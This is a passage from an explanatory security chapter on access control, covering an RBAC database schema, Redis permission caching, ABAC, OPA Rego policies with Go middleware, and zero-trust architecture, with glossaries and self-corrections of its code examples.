**Junction table (`role_permissions`)** — A table whose only job is to link two other tables in a many-to-many relationship: one role has many permissions, and one permission belongs to many roles. Each row says "this role has this permission". `user_roles` plays the same part for users and roles.

**Multi-tenant / `tenant_id`** — *Multi-tenant* software serves many separate customer organisations ("tenants") from one system, keeping their data apart. `tenant_id` says which customer a row belongs to, so that "admin" at company A is not admin at company B.

**`TIMESTAMPTZ` and `NOW()`** — A column type for a date and time *with time zone*, and a function returning the current moment.

**`granted_at`, `granted_by`, `expires_at`** — Bookkeeping columns: when a role was given, by whom, and when it automatically stops. A time-limited role is useful for *break-glass access*: emergency elevated access, named after "break glass in case of fire". It is temporary and logged.

**`COALESCE(tenant_id, '000...')`** — Returns the first non-empty value: here, if there is no tenant, use an all-zeros UUID. It is used so that "no tenant" can still take part in uniqueness (since NULLs normally are not considered equal).

**Index (`CREATE INDEX`)** — An extra lookup structure the database keeps, like a book's index, so it can find rows by particular columns without scanning the whole table. It makes reads much faster and writes slightly slower. `idx_user_roles_user` indexes user and tenant together.

**`CREATE FUNCTION ... RETURNS BOOLEAN`** — Stores a reusable routine in the database that returns true or false. `$$ ... $$` just fences the body of the function. `LANGUAGE SQL` says the body is plain SQL; `STABLE` promises that within one query the same inputs give the same output, helping the database optimise.

**Parameters (`p_user_id`...)** — Inputs to the function (the `p_` prefix is just a naming habit for "parameter").

**`SELECT EXISTS ( SELECT 1 FROM ... WHERE ... )`** — Asks "is there at least one matching row?" and answers true or false. `SELECT 1` means we don't care about the contents, only existence.

**`FROM`, `JOIN ... ON`** — `FROM` names the table to read; `JOIN` combines rows from two tables where the `ON` condition matches (such as the same `role_id`). `ur`, `rp`, `p` are short nicknames (aliases) for tables.

**`WHERE`, `AND`, `OR`, `IS NULL`, `>`** — Filtering conditions. `AND` needs all true; `OR` needs one; `IS NULL` tests for "no value"; `>` means "greater than", so `expires_at > NOW()` means "not expired yet".

**Row-level filtering** — Restricting a query so it returns only the rows a user is allowed to see.

**Hot path / "used on every API request"** — Code executed constantly, so it has to be fast; this is why indexes and caching are mentioned.

*Note:* in PostgreSQL a `PRIMARY KEY` cannot contain an expression such as `COALESCE(...)`, so the `user_roles` definition as written would be rejected. The usual fix is a normal primary key (such as a surrogate id) plus a separate `UNIQUE INDEX` on `(user_id, role_id, COALESCE(tenant_id, '0000...'))`. The lesson about designing the table is unaffected.

</details>

```sql
-- Core RBAC schema
CREATE TABLE roles (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    name TEXT UNIQUE NOT NULL,       -- e.g., 'admin', 'editor', 'viewer'
    description TEXT
);

CREATE TABLE permissions (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    resource TEXT NOT NULL,          -- e.g., 'products', 'orders', 'users'
    action TEXT NOT NULL,            -- e.g., 'read', 'create', 'update', 'delete'
    UNIQUE (resource, action)
);

CREATE TABLE role_permissions (
    role_id UUID REFERENCES roles(id) ON DELETE CASCADE,
    permission_id UUID REFERENCES permissions(id) ON DELETE CASCADE,
    PRIMARY KEY (role_id, permission_id)
);

CREATE TABLE user_roles (
    user_id UUID NOT NULL,
    role_id UUID REFERENCES roles(id) ON DELETE CASCADE,
    tenant_id UUID,                  -- For multi-tenant: role scoped to tenant
    granted_at TIMESTAMPTZ DEFAULT NOW(),
    granted_by UUID,
    expires_at TIMESTAMPTZ,          -- Time-limited roles for break-glass access
    PRIMARY KEY (user_id, role_id, COALESCE(tenant_id, '00000000-0000-0000-0000-000000000000'))
);

-- Efficient permission check (used on every API request)
-- This must be fast: indexed and cached
CREATE INDEX idx_user_roles_user ON user_roles (user_id, tenant_id);
CREATE INDEX idx_role_perms_role ON role_permissions (role_id);

-- Function: check if user has permission (used in SQL-level row filtering)
CREATE FUNCTION user_has_permission(
    p_user_id UUID,
    p_tenant_id UUID,
    p_resource TEXT,
    p_action TEXT
) RETURNS BOOLEAN AS $$
    SELECT EXISTS (
        SELECT 1
        FROM user_roles ur
        JOIN role_permissions rp ON rp.role_id = ur.role_id
        JOIN permissions p ON p.id = rp.permission_id
        WHERE ur.user_id = p_user_id
          AND (ur.tenant_id = p_tenant_id OR ur.tenant_id IS NULL)
          AND (ur.expires_at IS NULL OR ur.expires_at > NOW())
          AND p.resource = p_resource
          AND p.action = p_action
    );
$$ LANGUAGE SQL STABLE;
```

#### Caching RBAC Decisions

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Cache** — A small, fast storage holding copies of results that are expensive to compute, so repeated requests are served quickly.
- *Analogy:* keeping your most used spices on the counter rather than walking to the pantry each time.

**Cache invalidation** — Removing or updating cached data when the original changes, so the cache does not give out stale (outdated) answers. Famously tricky. Here: when a user's role changes, delete their cached permissions.

**TTL (Time To Live)** — How long a cached item may live before it expires automatically. `PERMISSION_CACHE_TTL = 300` means 300 seconds = 5 minutes. A TTL is a safety net in case an explicit invalidation is missed.

**Redis** — A very fast database that keeps data in memory (RAM) rather than on disk, commonly used for caches. `redis.Redis(host='redis', port=6379, db=0)` connects to a Redis server: `host` is the machine's name, `port` the numbered door on it (6379 is Redis's usual), `db=0` chooses the first of its numbered internal databases.

**Key-value store / cache key** — Redis stores values under names called *keys*. `permissions:{tenant_id}:{user_id}` builds a unique key per user per tenant. `r.get(key)` fetches, `r.setex(key, seconds, value)` stores with an expiry, `r.delete(key)` removes.

**Permission string** — A text like `"products:read"` combining resource and action. A *set* of them (`{"products:read", "orders:read"}`) is a collection without duplicates, ideal for "is this one in the set?" checks, which are very fast.

**Python constructs** — `import` loads other code; `def` defines a function; `-> set[str]` is a type hint meaning "returns a set of text values"; `if cached:` runs when something was found; `return` gives back a result; `set(...)` builds a set; `{row['perm'] for row in permissions}` is a *set comprehension*, a compact way of building a set from query results; `f"...{x}..."` is an *f-string* that inserts values into text.

**JSON `json.dumps` / `json.loads`** — Convert Python data to JSON text (to store in Redis, which stores text) and back. `list(perms)` converts the set to a list first because JSON has no sets.

**Parameterised query (`%s`)** — Placeholders in SQL filled in separately with `[user_id, tenant_id]`. This prevents *SQL injection*, an attack where malicious text typed by a user is interpreted as SQL commands. Never build SQL by gluing text together.

**SQL pieces used** — `SELECT DISTINCT` removes duplicates; `p.resource || ':' || p.action` joins text (`||` is SQL's text-join) to form `products:read`; `AS perm` names the result column; the JOINs and WHERE clauses are as in "RBAC Data Model" above.

**Decorator (`@wraps`, `def decorator(f)`)** — A function that wraps another function to add behaviour before or after it, applied with `@name` above the function. `require_permission("products", "create")` produces a decorator that, before running the route's code, checks whether the user has `products:create`.
- *Analogy:* a security guard standing at the door of a room; the room's own code only runs if the guard lets you through.

**`*args, **kwargs`** — A way of saying "accept whatever inputs I am given and pass them through unchanged". Lets the wrapper stand in for any function.

**Route handler / `@app.route("/api/products", methods=["POST"])`** — A function that answers requests for a certain address and HTTP verb. This line of the Flask web framework says: run `create_product` when someone sends a `POST` to `/api/products`.

**Middleware** — Code that runs on every request before the main handler, for shared jobs such as checking identity. "User identity injected by JWT middleware" means an earlier step already validated the token and attached `request.user_id` and `request.tenant_id`.

**HTTP 403 Forbidden** — The status code meaning "I know who you are, but you are not allowed". (Compare 401, "I do not know who you are".) The code returns a JSON error and the number `403`.

**`...` (ellipsis)** — In the code, a placeholder meaning "the real body is not shown".

**`grant_role`** — The action of giving a user a role: insert a row into `user_roles`, then immediately delete the user's cache entry so the next request sees the new permission.

**Cache at login time** — The text says the cache is filled at login. The code actually fills it lazily (on the first check after a miss, or after expiry). Both work; lazy is the more common.

**Stale permissions** — Out-of-date cached rights. With a 5-minute TTL and explicit deletion, the worst case is short.

</details>

RBAC checks occur on every API request. A database query on every request is too slow. The solution: cache the user's full permission set in Redis at login time, invalidate on role change.

```python
import json
import redis
from functools import wraps

r = redis.Redis(host='redis', port=6379, db=0)

PERMISSION_CACHE_TTL = 300  # 5 minutes

def get_user_permissions(user_id: str, tenant_id: str) -> set[str]:
    """
    Returns set of permission strings: "resource:action"
    Example: {"products:read", "products:create", "orders:read"}
    """
    cache_key = f"permissions:{tenant_id}:{user_id}"
    
    cached = r.get(cache_key)
    if cached:
        return set(json.loads(cached))
    
    # Fetch from DB (one query for all permissions)
    permissions = db.execute("""
        SELECT DISTINCT p.resource || ':' || p.action AS perm
        FROM user_roles ur
        JOIN role_permissions rp ON rp.role_id = ur.role_id
        JOIN permissions p ON p.id = rp.permission_id
        WHERE ur.user_id = %s
          AND (ur.tenant_id = %s OR ur.tenant_id IS NULL)
          AND (ur.expires_at IS NULL OR ur.expires_at > NOW())
    """, [user_id, tenant_id])
    
    perms = {row['perm'] for row in permissions}
    
    # Cache for 5 minutes. Invalidate explicitly on role change.
    r.setex(cache_key, PERMISSION_CACHE_TTL, json.dumps(list(perms)))
    
    return perms

def require_permission(resource: str, action: str):
    """Decorator for route handlers."""
    def decorator(f):
        @wraps(f)
        def wrapper(*args, **kwargs):
            # User identity injected by JWT middleware
            user_id = request.user_id
            tenant_id = request.tenant_id
            
            perms = get_user_permissions(user_id, tenant_id)
            required = f"{resource}:{action}"
            
            if required not in perms:
                return {"error": "forbidden",
                        "required": required}, 403
            
            return f(*args, **kwargs)
        return wrapper
    return decorator

# Usage
@app.route("/api/products", methods=["POST"])
@require_permission("products", "create")
def create_product():
    ...

# Cache invalidation on role change:
def grant_role(user_id: str, tenant_id: str, role_id: str):
    db.execute("INSERT INTO user_roles ...", [user_id, tenant_id, role_id])
    # Invalidate cache immediately so next request reflects new permissions
    r.delete(f"permissions:{tenant_id}:{user_id}")
```

#### Attribute-Based Access Control (ABAC)

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Attribute** — A property of something: a user's region, a product's owner, the time of the request. ABAC makes decisions from such attributes.

**ABAC (Attribute-Based Access Control)** — Instead of only asking "does this user hold a role that permits this?" (RBAC), ABAC asks a richer question using properties of the user, the resource and the situation: "may an editor update *this* product, if they own it, in their region, during working hours?".
- *Analogy:* RBAC is "staff may enter the office". ABAC is "staff may enter their own department's floor on weekdays from 9 to 6".

**Blanket permission** — One broad permission applying to all items of a type, for example "editors can update *any* product".

**`owner_id`, `region`, `timezone`** — Attributes of the product or user used in the rule. `user.id` is the person's id; `product.owner_id == user.id` means "this person owns this product".

**`request.time BETWEEN 09:00 AND 18:00 IN user.timezone`** — A time-of-day condition, interpreted in the user's local time zone.

**Policy (natural language)** — Here an English description of the rule rather than formal code. A formal version appears in the next section.

**Expressive vs hard to audit** — *Expressive* means able to describe many subtle rules. *Auditing* is reviewing who can do what. More expressive rules are harder to reason about and audit, because the answer depends on many changing facts.

**Ownership check (application-level)** — Code in the application that verifies "is this the user's own item?", combined with a simple role check. A practical compromise between RBAC and full ABAC.

**OPA** — A policy engine for writing ABAC-style rules as code. *(explained fully in "4. Open Policy Agent (OPA): Decoupled Policy Enforcement" below)*

</details>

RBAC defines permissions on resource types. ABAC adds conditions on resource attributes:

```
RBAC: "Editors can update products" → blanket permission
ABAC: "Editors can update products THEY OWN IN THEIR REGION"

ABAC policy (natural language):
  ALLOW update product IF:
    user.role == 'editor'
    AND product.owner_id == user.id
    AND product.region == user.region
    AND request.time BETWEEN 09:00 AND 18:00 IN user.timezone

ABAC is more expressive but harder to reason about and audit.
Prefer RBAC + application-level ownership checks for most cases.
Use ABAC (via OPA) when permission conditions depend on resource attributes.
```

---

### 4. Open Policy Agent (OPA): Decoupled Policy Enforcement

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Policy** — A written set of rules saying who may do what, under which conditions. For example: "editors may update products they own".

**Policy engine** — A program whose only job is to read rules and answer "allowed or not?" for a given situation. You hand it the facts (who, what, where); it hands back a decision.
- *Analogy:* a judge who knows the law book: bring the case, receive the verdict.

**OPA (Open Policy Agent)** — A widely used open-source policy engine (pronounced "oh-pah"), graduated in the Cloud Native Computing Foundation, the nonprofit that hosts Kubernetes. It reads rules written in a language called Rego.

**Decouple** — Separate two things so that each can change without touching the other. Here, rules live in one place (policy files), not scattered through the code of every service.

**Embedding authorization logic in every microservice** — Writing permission-checking `if` statements inside each small program. The problem: rules get duplicated, drift apart, and a rule change means redeploying everything. *(microservice explained fully in "Prerequisites" above)*

**Sidecar** — A helper program running right next to the main program (same machine or Kubernetes *pod*, a group of programs that run together). The service asks the local OPA over a fast local connection: "is this allowed?". *(also explained in "Prerequisites" above)*

**API call** — One program asking another over the network (or locally) to do something and return a result. A service can also call OPA as a separate, shared service.

**Policy enforcement point vs decision point** — The service enforces (allows or blocks); OPA decides. This separation is the central idea of the section.

</details>

OPA is a general-purpose policy engine that decouples policy from application code. Instead of embedding authorization logic in every microservice, services ask OPA "is this allowed?" via a local sidecar or API call.

#### Policy as Code (Rego Language)

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Policy as code** — Writing rules as text files that are stored in version control (a system, like Git, that records every change), reviewed by colleagues, tested automatically and deployed like any other software, instead of clicking through settings screens. Benefits: history, review, repeatability.

**Rego** — The purpose-built language used by OPA. It is *declarative*: you describe what must be true for access to be allowed, not the step-by-step instructions.

**`#` comments** — Lines starting with `#` are notes for humans.

**`package products`** — A label grouping the rules into a namespace named `products`, so that they do not clash with other rules. The question asked later is `data.products.allow`: the value `allow` inside package `products`.

**`import future.keywords.if` / `.in`** — Switches on the modern keywords `if` and `in` for older OPA versions. In recent OPA versions (1.0 and later) they are on by default.

**`default allow = false`** — If no rule says "allow", the answer is `false`. This is the *deny by default* (or "fail closed") principle: access exists only when explicitly granted, which is a core zero-trust and least-privilege habit.

**Rule (`allow if { ... }`)** — A rule says "`allow` is true **if** everything inside the braces is true". Every line in the braces is a condition, and **all** lines must hold (an implicit AND). When you write several rules with the same name (`allow` appears four times), the result is true if **any** of them holds (an implicit OR).

**`input`** — The data supplied with each question: the request's method, the user, the resource. Dots reach inside: `input.user.tenant_id` means "the tenant id of the user in the input".

**`data`** — Extra reference information loaded into OPA beside the policies (for example a table of plan quotas). `data.quotas[input.user.plan].requests_per_hour` looks up the quota for the user's plan and reads its hourly limit.

**`==`** — Equals test. `input.method == "GET"` is true only for GET requests. In the rules, comparing `input.user.tenant_id == input.resource.tenant_id` makes sure users only touch their own organisation's data (tenant isolation).

**`in`** — Membership test: `"user" in input.user.roles` is true if "user" appears in the list of roles. `some role in ["editor", "admin"]` means "there exists some role in this list ... " and the next line checks that the user has it.

**`input.method in ["PUT", "DELETE"]`** — True if the method is either one.

**HTTP methods** — GET reads, POST creates, PUT updates, DELETE removes.

**Ownership check** — `input.resource.owner_id == input.user.id` means the user is the one who created or owns the item.

**Rate limit / quota** — A cap on how many requests a user may make per period. `request_count_this_hour` is how many they have made; the rule denies if it exceeds their plan's allowance. A *plan* is the customer's subscription tier (free, pro...).

**`deny`** — A rule that, when true, marks a request as forbidden.

*Note:* the policy as written defines `deny` but the question the Go code asks is only `data.products.allow`, so the `deny` rule has no effect on the result. To make the quota rule work, `allow` rules would need an extra `not deny` condition (or the query should check both). Treat it as an illustration of the syntax.

*Note:* the `allow` rules for POST, PUT and DELETE also require the tenant to match, which is how multi-tenant separation is expressed. The comment above the fourth rule says "or admins", which is why the admin rule exists separately.

</details>

```rego
# policies/products.rego
package products

import future.keywords.if
import future.keywords.in

# Default: deny everything
default allow = false

# Rule: allow GET (read) for any authenticated user in the tenant
allow if {
    input.method == "GET"
    input.user.tenant_id == input.resource.tenant_id
    "user" in input.user.roles
}

# Rule: allow POST (create) for editors and admins
allow if {
    input.method == "POST"
    input.user.tenant_id == input.resource.tenant_id
    some role in ["editor", "admin"]
    role in input.user.roles
}

# Rule: allow PUT (update) for editors who OWN the resource, or admins
allow if {
    input.method == "PUT"
    input.user.tenant_id == input.resource.tenant_id
    "editor" in input.user.roles
    input.resource.owner_id == input.user.id   # Ownership check
}

allow if {
    input.method in ["PUT", "DELETE"]
    input.user.tenant_id == input.resource.tenant_id
    "admin" in input.user.roles
}

# Rule: rate limit — deny if user has exceeded quota (from external data)
deny if {
    input.user.request_count_this_hour > data.quotas[input.user.plan].requests_per_hour
}
```

#### OPA Integration in Go

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Go (Golang)** — A programming language created at Google, popular for servers and cloud tools because it is fast and handles many simultaneous tasks well. Many cloud tools (including OPA, Kubernetes and Docker) are written in it.

**Middleware** — A step that wraps the real request handler: every request goes through the middleware first, then (if allowed) on to the real code. Here the OPA middleware asks OPA for a decision and either blocks (403) or passes the request on.
- *Analogy:* airport security between the street and the gates.

**`package middleware`** — Declares that this file belongs to a Go package (a named group of code) called `middleware`.

**`import (...)`** — Lists other packages used: `context` (carries deadlines and request-scoped values), `encoding/json` (JSON handling), `net/http` (web server tools), and `github.com/open-policy-agent/opa/rego` (OPA's engine as a library, so it runs inside the program).

**`type OPAMiddleware struct { query rego.PreparedEvalQuery }`** — Defines a new kind of object (a `struct`) that bundles data: here, the already-prepared policy query.

**`func NewOPAMiddleware(policyPath string) (*OPAMiddleware, error)`** — A function (`func`) taking text input (a file path) and returning two things: a pointer `*` (a reference to an object, avoiding copying) and an `error`.  Go functions often return a result plus an error.

**`:=`** — Declares and assigns a new variable in one step: `query, err := ...`.

**`err != nil` / `nil`** — `nil` means "nothing". `if err != nil { return nil, err }` is Go's standard way to stop and report if something failed.

**`rego.New(rego.Query("data.products.allow"), rego.Load(...)).PrepareForEval(ctx)`** — Build an OPA query asking "what is `allow` in package `products`?", load the policy files from disk, and *pre-compile* them. Compiling once at start-up is why later decisions are fast.

**`context.Background()`** — An empty starting context, meaning "no deadline, nothing special".

**Method receiver `(m *OPAMiddleware) Authorize(...)`** — Attaches a function to the struct so you can call `m.Authorize(...)`.

**`http.Handler`, `http.HandlerFunc`, `w`, `r`** — Go's web building blocks. A *handler* answers requests. `w` (ResponseWriter) is where you write the reply; `r` (Request) holds what the client sent. `Authorize` takes the next handler and returns a new handler that checks permission first.

**Closure** — A function created inside another function that remembers variables from around it. The returned handler remembers `next` and `m`.

**`r.Context().Value("user").(UserClaims)`** — Gets the user's identity (put there by earlier JWT middleware) out of the request's context, and *asserts* it is of type `UserClaims`. If it is absent this crashes (panics); production code should check.

**`extractResourceFromPath(r.URL.Path)`** — A helper (not shown) working out which resource is being touched from the web address. `r.Method` is GET/POST etc.; `r.URL.Path` is the address path.

**`map[string]interface{}`** — A dictionary with text keys and values of any type. Used to build the JSON-like `input` passed to OPA. Nested maps give the `input.user.id` structure the Rego rules expect.

**`m.query.Eval(ctx, rego.EvalInput(input))`** — Run the prepared policy against this request's input.

**`results`, `len(results) == 0`, `results[0].Expressions[0].Value.(bool)`** — OPA returns a list of results. Empty means undefined (no rule gave an answer); otherwise the first value should be a boolean. `!` means "not". `||` means "or". So: deny if no result, or if the decision is false.

**`http.Error(w, msg, code)`, `http.StatusForbidden`, 500** — Sends an error reply. `403` (`StatusForbidden`) means "not allowed". `500` means an internal server problem (here, the policy engine itself failed). Failing closed on engine error is the safe choice.

**`next.ServeHTTP(w, r)`** — Passes the request on to the real handler: only reached if allowed.

**Compiled / prepared query and performance numbers** — A *compiled* policy is translated once into a faster internal form. `<1ms` means "less than one millisecond" (a thousandth of a second). Complex policies with large data take 2 to 10 ms. A *pod* is Kubernetes's smallest deployable unit (one or more programs sharing a network). A sidecar OPA in the same pod adds under 0.5 ms; a separate OPA service adds 1 to 3 ms *network round-trip* (the time for a message to go and the reply to come back).

*Note:* `http.Error` overwrites the `Content-Type` header with plain text, so the earlier `w.Header().Set("Content-Type", "application/json")` is ineffective. Also, string keys in `context.Value("user")` are discouraged in Go (a custom key type is recommended), and new OPA releases use the `v1` import path (`github.com/open-policy-agent/opa/v1/rego`). These do not change the lesson.

</details>

```go
package middleware

import (
    "context"
    "encoding/json"
    "net/http"
    
    "github.com/open-policy-agent/opa/rego"
)

type OPAMiddleware struct {
    query rego.PreparedEvalQuery
}

func NewOPAMiddleware(policyPath string) (*OPAMiddleware, error) {
    // Pre-compile the policy (done once at startup)
    query, err := rego.New(
        rego.Query("data.products.allow"),
        rego.Load([]string{policyPath}, nil),
    ).PrepareForEval(context.Background())
    
    if err != nil {
        return nil, err
    }
    return &OPAMiddleware{query: query}, nil
}

func (m *OPAMiddleware) Authorize(next http.Handler) http.Handler {
    return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
        // Build OPA input from request context
        // (user identity was injected by JWT middleware earlier in the chain)
        user := r.Context().Value("user").(UserClaims)
        resource := extractResourceFromPath(r.URL.Path)
        
        input := map[string]interface{}{
            "method": r.Method,
            "path":   r.URL.Path,
            "user": map[string]interface{}{
                "id":        user.ID,
                "tenant_id": user.TenantID,
                "roles":     user.Roles,
            },
            "resource": map[string]interface{}{
                "id":       resource.ID,
                "type":     resource.Type,
                "owner_id": resource.OwnerID,
                "tenant_id": resource.TenantID,
            },
        }
        
        // Evaluate policy (sub-millisecond for compiled query)
        results, err := m.query.Eval(context.Background(), rego.EvalInput(input))
        if err != nil {
            http.Error(w, `{"error":"policy_evaluation_error"}`, 500)
            return
        }
        
        // Check result
        if len(results) == 0 || !results[0].Expressions[0].Value.(bool) {
            w.Header().Set("Content-Type", "application/json")
            http.Error(w, `{"error":"forbidden"}`, http.StatusForbidden)
            return
        }
        
        next.ServeHTTP(w, r)
    })
}
```

**OPA performance characteristics:**
- Compiled (PreparedEvalQuery): <1ms for most policies
- Complex policies with large data sets: 2-10ms
- OPA deployed as sidecar (same pod): <0.5ms network overhead
- OPA deployed as service: 1-3ms network round-trip

---

### 5. Zero-Trust Network Architecture (BeyondCorp Model)

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Network architecture** — The overall plan of how computers are connected and who may talk to whom.

**Perimeter** — The boundary around a protected network, like the walls of a castle. **Perimeter security** trusts everything inside the wall and distrusts everything outside it, using a **firewall** (a program or device that allows or blocks network traffic by rules) as the gate.

**Corporate network / VPN** — The company's private network. A *VPN (Virtual Private Network)* is an encrypted tunnel that lets a remote employee's laptop join that private network from outside, as if sitting in the office.

**Zero-trust** — The opposite philosophy: location grants no trust; every request must prove identity and context. *(explained fully in the chapter title block at the top)*

**BeyondCorp** — Google's long-running programme (starting around 2011 after a major attack) to remove the trusted-internal-network idea. Employees reach internal apps from any network, and every request is judged on who the person is and how healthy their device is.

**Breach the perimeter** — Get past the outer defence. **Phishing** is tricking someone, usually by fake email or website, into revealing a password or running malicious software. A **VPN vulnerability** is a flaw in the VPN product that lets attackers in. An **insider threat** is harm done by someone who already has legitimate access (a disgruntled employee, or a compromised account).

**Lateral movement** — After an attacker gets one foothold, hopping from machine to machine inside the network, looking for valuable data. Perimeter security makes this easy because everything inside trusts everything else.
- *Analogy:* a burglar who gets through the front door of a building with no locked interior doors.

**Cloud / multi-cloud** — *Cloud* computing means renting computing power over the Internet from providers such as Amazon (AWS), Google (GCP) or Microsoft (Azure). *Multi-cloud* means using several of them at once. Programs run across several providers and many data centres, so no single "inside" exists.

**Microservices in Kubernetes** — Many small programs run and managed by *Kubernetes*, a system that starts, stops and moves programs across many servers. They constantly come and go and change network addresses, so "trust this address" is meaningless. *(microservices explained fully in "Prerequisites" above)*

**Remote employees** — People working from homes and cafes, outside the old office network.

**Supply chain attack / vector** — Attacking a supplier so that the harm arrives through a trusted route. A *vector* is the route an attack uses. **SolarWinds** is the standard example: attackers poisoned a vendor's software update, and thousands of customers installed it trusting the vendor. *(explained fully in "7. Supply Chain Security: SLSA, SBOM, and Sigstore" below)*

**Compromised supplier** — A vendor whose systems have been taken over by an attacker.

</details>

The traditional "perimeter security" model assumes everything inside the corporate network is trusted and everything outside is untrusted. This model fails because:

1. **Lateral movement:** Once an attacker breaches the perimeter (via phishing, VPN vulnerability, insider threat), they have unrestricted internal access
2. **Cloud doesn't have a perimeter:** Microservices in Kubernetes, multi-cloud deployments, remote employees — the "inside" and "outside" distinction is meaningless
3. **Supply chain attacks:** SolarWinds demonstrated that even a trusted internal tool can be a vector if the supplier is compromised

#### Zero-Trust Principles (Google BeyondCorp Model)

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Traditional perimeter model** — "Inside the network means trusted (access everything). Outside means untrusted (blocked at the firewall)." Simple but brittle: the failure mode is that one attacker on the inside gets everything.

**Evaluated independently** — Each request is judged on its own merits and not assumed safe because an earlier request from the same place was fine.

**Identity + device posture + context + policies** — The four ingredients of a zero-trust decision:
- *Identity* — who is asking (verified by a token or a certificate).
- *Device posture* — the health and trustworthiness of the device: is the disk encrypted? is the operating system up to date? is it a company-managed device?
- *Context* — circumstances of the request: time of day, location, whether the behaviour is unusual.
- *Policies* — the rules combining the above into allow or deny.

**Three pillars** — Verify identity, verify device, verify context.

**JWT / mTLS certificates** — Two ways to prove identity: a signed token, or a digital certificate presented during a TLS connection where both sides authenticate each other. *(JWT explained fully in "2. JWT: Structure, Validation, and Vulnerabilities"; mTLS explained fully in "Prerequisites" above)*

**Certificate (as device identity)** — A digital ID card installed on a device by the company that proves "this is a managed company laptop".

**MDM (Mobile Device Management)** — Software that a company uses to manage, configure and check the health of employees' phones and laptops (force updates, remote wipe, confirm disk encryption). Zero-trust uses its answers as part of the decision.

**IP address (10.0.0.1, 203.0.113.45)** — The numeric address of a computer on a network (four numbers 0 to 255 separated by dots). Addresses beginning `10.` are *private*: reserved for internal networks and not reachable from the open Internet. `203.0.113.x` is a block reserved for documentation examples, here standing for "some external Internet address". Zero-trust treats both identically: the address is not evidence of anything.

**Anomaly / behaviour** — Something unusual compared with normal patterns, such as an engineer logging in from a new country at 3 am.

**`→` arrows** — In the snippet, `→` means "gives" or "results in".

</details>

```
Traditional Perimeter Model:
  Inside network → Trusted (access everything)
  Outside network → Untrusted (blocked at firewall)
  
  Failure mode: attacker on internal network → full access

Zero-Trust Model:
  EVERY request → Evaluated independently regardless of network location
  Trust is never granted by network location
  Trust is granted by: Identity + Device posture + Context + Policies
  
  Three pillars:
  1. Verify Identity    — who is this? (JWT, mTLS certificates)
  2. Verify Device      — is this device healthy and authorized? (certificate, MDM)
  3. Verify Context     — is this request reasonable? (time, location, behavior)
  
  Result: A request from 10.0.0.1 (internal) is treated the SAME as 
          a request from 203.0.113.45 (external internet)
          Both must prove identity, device compliance, and context
```

#### Implementing Zero-Trust in Microservices

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Layer** — A level in a stack of protections; the design uses three, each catching what others miss ("defence in depth").

**Service identity** — A way for a program (not a person) to prove who it is. Each microservice gets its own cryptographic certificate: a digital ID card with a private key only that service holds.

**mTLS (mutual TLS)** — Both sides of a connection present certificates, so Service B knows it is really talking to Service A and not an impostor, and the traffic is encrypted. *(explained fully in "Prerequisites" above)*

**SPIFFE / SPIRE** — *SPIFFE* (Secure Production Identity Framework For Everyone) is a standard naming scheme for service identities, such as `spiffe://example.org/ns/default/sa/products-service`. *SPIRE* is the software that issues and renews these identities automatically. Together they give every program a short-lived ID card without humans handling keys.

**Pod** — The smallest unit Kubernetes runs: one or more tightly connected programs sharing a network address. "Compromises one pod" means an attacker has taken over one running program instance.

**Compromise** — Attacker gains control of something.

**Without mTLS / with mTLS** — Without: an attacker inside the network who controls one pod can send requests to any service as if they were anyone. With: they can only do what that pod's own identity is allowed to do.

**Authorization at every service** — Each service applies its own rule check, rather than relying on a single gate at the edge. Even a trusted, authenticated caller may only call specific endpoints with specific permissions (*least privilege*, giving only the minimum access needed).

**Kubernetes NetworkPolicy** — A Kubernetes rule setting which pods may communicate with which at the network level (like a firewall between pods).

**Istio AuthorizationPolicy** — A rule in the Istio service mesh (a layer of sidecar proxies that manages service-to-service traffic) saying which identities may call which services and endpoints. *(service mesh explained fully in "Prerequisites" above)*

**YAML** — A human-friendly text format for configuration, using indentation for structure and `- ` for list items. `key: value` pairs. Used by Kubernetes and Istio.

**Fields in the Istio YAML**
- `apiVersion` and `kind` — which Kubernetes feature and type of object this file defines.
- `metadata.name`, `namespace` — the object's name, and the namespace, a named partition of a cluster that groups related objects (`default` is the standard one).
- `spec.selector.matchLabels: app: inventory-service` — "this policy applies to programs labelled `inventory-service`". A *label* is a key-value tag.
- `rules` — a list of allow-rules. Each has a `from` (who may call) and a `to` (what they may do).
- `principals: "cluster.local/ns/default/sa/products-service"` — the caller identity, written as cluster name, namespace and **ServiceAccount** (a Kubernetes identity for a program, like a user account for software). Only that account's calls match.
- `operation.methods: ["GET"]` and `paths: ["/api/inventory/*"]` — which HTTP verbs on which address patterns; `*` is a wildcard meaning "anything here".
- The result: products-service may only read inventory; admin-service may read, create, update and delete it. All others are denied.

**Request context evaluation** — Beyond identity, asking "is this request reasonable?" Examples: *unusual time* (a service that normally works 9 to 5 calling at 3 am), *unusual volume* (100 times the normal request rate, perhaps stealing a lot of data; stealing data out is called *exfiltration*), *unusual target* (suddenly calling an endpoint never used before).

**Endpoint** — A specific address on a service that performs one job.

**Anomaly detection** — Automatic detection of unusual patterns by comparing current behaviour against normal.

**Observability** — Collecting measurements, logs and traces from a running system so you can see what it is doing. *Note:* in this curriculum the dedicated observability chapter is Chapter 10 (Chapter 22 covers reliability engineering), so the "Chapter 22 observability" reference in the text may be a numbering slip.

